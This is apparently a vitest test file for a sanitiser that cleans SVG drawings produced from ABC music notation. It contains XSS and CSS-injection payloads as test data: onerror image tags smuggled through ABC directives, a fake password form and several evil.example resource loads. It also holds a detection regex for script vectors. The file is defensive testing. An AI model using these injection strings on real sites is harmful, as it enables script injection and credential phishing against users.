import { readdirSync, readFileSync } from "node:fs";
import createDOMPurify from "dompurify";
import { JSDOM } from "jsdom";
import { describe, expect, it } from "vitest";
import { cleanDrawingCss, cleanDrawingMarkup } from "../src/engine/cleanMarkup.js";
import { abc2svgDraw, abcjsSizedLayout } from "../src/engine/draw.js";
import { nodeAbc2svg } from "../src/engine/node.js";
import { withoutScriptDirectives } from "../src/engine/scriptDirectives.js";
import { renderUserMarkdown } from "./helpers.js";

/** Ported from AbcMusicStudio's `cleanMarkup.test.ts`, with a private jsdom window in place of the jsdom environment. */
const page = new JSDOM("<!DOCTYPE html><html><head></head><body></body></html>");
const DOMPurify = createDOMPurify(page.window);
const { document } = page.window;
const getComputedStyle = page.window.getComputedStyle.bind(page.window);

const FIXTURES = new URL("./fixtures/parity/", import.meta.url);
const MODEL_FIXTURES = readdirSync(FIXTURES)
  .filter((name) => name.endsWith(".abc"))
  .map((name) => ({ id: name, abc: readFileSync(new URL(name, FIXTURES), "utf8") }))
  // The ordinary tunes: drawn, and carrying no markup of their own for the cleaning to take out.
  .filter((fixture) => !fixture.abc.includes("<") && drawn(fixture.abc).includes("<svg"));

const IMG = "<img src=x onerror=alert(1)>";
const HEAD = "X:1\nT:Probe\nM:4/4\nL:1/8\nK:G\n";

/** Each put an `<img onerror>` in the drawing after `withoutScriptDirectives` (measured 2026-12-25). */
const PAYLOADS: Record<string, string> = {
  "a background colour": `X:1\n%%bgcolor red">${IMG}\nT:Probe\nM:4/4\nL:1/8\nK:G\nGABc d2d2|\n`,
  "a tempo text": `X:1\nT:Probe\nM:4/4\nL:1/8\nQ:"${IMG}" 1/4=120\nK:G\nGABc d2d2|\n`,
  "an inline setfont": `${HEAD}[I:setfont-1 x</style>${IMG} 20] "$1hi"GABc d2d2|\n`,
};
const RUNS = /<img|<script|<foreignObject|<form|<input|<video|<iframe|<a[\s>]|\son[a-z]+\s*=|javascript:/i;

/** The rule a comment tries to slip past the reader. */
const HIDDEN_RULE = /display|body/;
/** What the injected CSS in the test below adds; none of it may stay. */
const ADDED = /evil|@import|body|input|display|@media/;

function drawn(abc: string): string {
  return abc2svgDraw(nodeAbc2svg(), withoutScriptDirectives(abc), {
    layout: abcjsSizedLayout(700),
  }).markup;
}

/** Through the guard until 2026-12-27, when it learned to read `\u` escapes as abc2svg does. */
const ESCAPED_FONT =
  "X:1\n%%titlefont x\\u003c/style\\u003e\\u003cimg src=x onerror=alert(1)\\u003e 20\nT:Probe\nM:4/4\nL:1/8\nK:G\nGABc d2d2|\n";

describe("a drawing is cleaned before it reaches a page", () => {
  it("stops the markup an escaped font carries at the guard now", () => {
    expect(withoutScriptDirectives(ESCAPED_FONT)).not.toContain("titlefont");
    expect(drawn(ESCAPED_FONT)).not.toMatch(RUNS);
  });

  for (const [name, abc] of Object.entries(PAYLOADS)) {
    it(`removes the markup ${name} carries`, () => {
      expect(drawn(abc)).toMatch(RUNS);
      expect(cleanDrawingMarkup(DOMPurify, drawn(abc))).not.toMatch(RUNS);
    });

    it(`removes it from a server-drawn :::abc block (${name})`, () => {
      const html = renderUserMarkdown(`:::abc\n${abc}:::\n`, { openInApp: false });
      expect(html).toContain("<svg");
      expect(html).not.toMatch(RUNS);
    });
  }

  it("keeps a <use> that points inside the drawing, and drops every outside address", () => {
    const svg =
      '<svg xmlns:xlink="http://www.w3.org/1999/xlink"><defs><path id="a"/></defs><use xlink:href="#a"/><use href="#a" xlink:href="https://evil.example/x.svg#a"/><use href="//evil.example/x.svg#a"/></svg>';
    const clean = cleanDrawingMarkup(DOMPurify, svg);
    // The second keeps its inside address and loses the outside one; the third has none left and goes.
    expect((clean.match(/<use/g) ?? []).length).toBe(2);
    expect(clean).not.toContain("evil");
  });

  it("keeps every element, class and data mark of an ordinary tune", () => {
    const tune = `X:1\nT:Kept\nC:Someone\nM:6/8\nL:1/8\nQ:3/8=100\n%%score (1 2)\nV:1\nV:2 clef=bass\nK:D\n[V:1]"D"!trill!A2B "G"~c3|:{g}d2e f2g|1 a3 a2z:|2 (3abc d3|]\nw: la la la\n[V:2]D,3 G,3|:D,3 D,3|1 A,3 A,3:|2 D,3 D,3|]\n`;
    const raw = drawn(tune);
    const clean = cleanDrawingMarkup(DOMPurify, raw);
    const count = (s: string, re: RegExp) => (s.match(re) ?? []).length;
    expect(count(clean, /<[a-zA-Z]/g)).toBe(count(raw, /<[a-zA-Z]/g));
    expect(count(clean, /class=/g)).toBe(count(raw, /class=/g));
    expect(count(raw, /<use/g)).toBeGreaterThan(0);
    expect(count(clean, /<use/g)).toBe(count(raw, /<use/g));
    expect(clean).toContain("<style");
  });

  it("drops HTML a tune breaks out with: a form, an input, a link, a video", () => {
    const html = `<form action="https://evil.example"><input name="password"></form><a href="https://evil.example">log in</a><video src="x"></video>`;
    const abc = `X:1\n%%titlefont x\\u003c/style\\u003e${html.replaceAll("<", "\\u003c").replaceAll(">", "\\u003e")} 20\nT:Probe\nM:4/4\nL:1/8\nK:G\nGABc d2d2|\n`;
    const clean = cleanDrawingMarkup(DOMPurify, `<svg><g>${html}</g></svg>${drawn(abc)}`);
    expect(clean).not.toMatch(RUNS);
    expect(clean).not.toContain("evil");
  });

  it("keeps abc2svg's own CSS, scopes any other class to SVG, and drops a rule, an import or an address a tune adds", () => {
    const own = `\n.f0-d1{font:20.0px text,serif}\n.jc8{baseline-shift:25%;font-size:75%;letter-spacing:-0.05em}\ntext.mid {text-anchor:middle}\n.bg1{filter:url(#bg1)}\n.f2-d1 text,tspan{white-space:pre}\n@font-face{\n font-family:music;\n src:url("data:application/octet-stream;base64,AAEA") format("truetype")}\n`;
    const added = `@import url(https://evil.example/a.css);\nbody{display:none}\n.f1-d1{font:12px x;background:url(https://evil.example/t.png)}\n@font-face{font-family:x;src:url(https://evil.example/f.woff)}\ninput[value^="a"]{color:red}\n@media all{.f2{color:red}}`;
    const clean = cleanDrawingCss(own + added);
    for (const rule of [
      ".f0-d1{font:20.0px text,serif}",
      ".jc8{baseline-shift:25%;font-size:75%;letter-spacing:-0.05em}",
      "text.mid{text-anchor:middle}",
      ".bg1{filter:url(#bg1)}",
      ".f2-d1 text,svg tspan{white-space:pre}",
      '@font-face{font-family:music;src:url("data:application/octet-stream;base64,AAEA") format("truetype")}',
      ".f1-d1{font:12px x}",
    ]) {
      expect(clean).toContain(rule);
    }
    expect(clean).not.toMatch(ADDED);
  });

  it("leaves the staff-line rule unscoped, since a <use> copy matches no svg-scoped selector", () => {
    expect(cleanDrawingCss(".slW{stroke:currentColor;fill:none;stroke-width:.7}")).toContain(
      ".slW{stroke:currentColor;fill:none;stroke-width:.7}",
    );
    expect(cleanDrawingCss(".slW,.flex{stroke:red}")).toContain(".slW,svg .flex,svg.flex{stroke:red}");
  });

  it("keeps only abc2svg's music font, never a tune's own @font-face or a local() font", () => {
    expect(cleanDrawingCss('@font-face{font-family:music;src:url("data:font/ttf;base64,AAEA")}')).toContain(
      "font-family:music",
    );
    for (const face of [
      '@font-face{font-family:Inter;src:url("data:font/ttf;base64,AAEA")}',
      "@font-face{font-family:music;src:local(Arial)}",
    ]) {
      expect(cleanDrawingCss(face)).toBe("");
    }
  });

  it("drops an image function in a declaration or an attribute", () => {
    expect(cleanDrawingCss('.f0{fill:image-set("https://evil.example/a.png" 1x)}')).toBe("");
    const clean = cleanDrawingMarkup(
      DOMPurify,
      `<svg><rect fill="image-set('https://evil.example/a.png' 1x)" width="1" height="1"/></svg>`,
    );
    expect(clean).not.toContain("evil");
  });

  it("reads a crafted sheet in linear time", () => {
    const started = performance.now();
    for (const css of [
      "/*".repeat(50_000),
      "a".repeat(200_000),
      `${";".repeat(100_000)}`,
      `@font-face{src:url(data:a/b,${"A".repeat(100_000)}${" ".repeat(100_000)}`,
      `${",".repeat(100_000)}{x:y}`,
      `${" ,".repeat(50_000)}{x:y}`,
    ]) {
      cleanDrawingCss(css);
    }
    expect(performance.now() - started).toBeLessThan(1000);
  });

  it("lets no comment hide a rule from the reader", () => {
    for (const css of [
      ".f0{font:12px x/*}*/;}body{display:none}",
      ".f0{font:12px x}/*{*/body{display:none}/*}*/",
      "/*/ body{display:none} /*/",
    ]) {
      expect(cleanDrawingCss(css)).not.toMatch(HIDDEN_RULE);
    }
  });

  it("keeps a kept rule off the page's own elements", () => {
    document.body.innerHTML = `<div class="flex" id="page">page</div><svg class="f0-d1"><text class="flex" id="drawn">x</text></svg>`;
    const style = document.createElement("style");
    style.textContent = cleanDrawingCss(".flex{color:rgb(255, 0, 0)}\nsvg{color:rgb(0, 0, 255)}");
    document.head.append(style);
    expect(getComputedStyle(document.getElementById("page") as unknown as Element).color).not.toBe("rgb(255, 0, 0)");
    expect(getComputedStyle(document.getElementById("drawn") as unknown as Element).color).toBe("rgb(255, 0, 0)");
    style.remove();
  });

  it("drops an image, an feImage and an outside filter address", () => {
    const svg = `<svg><defs><filter id="f"><feImage href="https://evil.example/a.png"/><feFlood flood-color="red"/></filter></defs><image href="https://evil.example/b.png"/><rect filter="url(https://evil.example/c.svg#f)" width="1" height="1"/><rect filter="u\\72l(https://evil.example/d.svg#f)" fill="\\75rl(https://evil.example/e.svg#p)" width="1" height="1"/><rect filter="url(#f)" width="1" height="1"/></svg>`;
    const clean = cleanDrawingMarkup(DOMPurify, svg);
    expect(clean).not.toContain("evil");
    expect(clean).toContain('filter="url(#f)"');
    expect(clean.toLowerCase()).toContain("<feflood");
  });

  it("loses no CSS rule abc2svg writes for the model fixtures", () => {
    const rules = (markup: string) =>
      [...markup.matchAll(/<style[^>]*>([\s\S]*?)<\/style>/g)].flatMap((m) =>
        [...m[1].matchAll(/[^{}]*\{[^{}]*\}/g)].map((r) => r[0].replace(/\s+/g, "")),
      );
    for (const fixture of MODEL_FIXTURES) {
      const raw = drawn(fixture.abc);
      const clean = cleanDrawingMarkup(DOMPurify, raw);
      expect(rules(clean).length, fixture.id).toBe(rules(raw).length);
      expect((clean.match(/<[a-zA-Z]/g) ?? []).length, fixture.id).toBe((raw.match(/<[a-zA-Z]/g) ?? []).length);
    }
  });
});
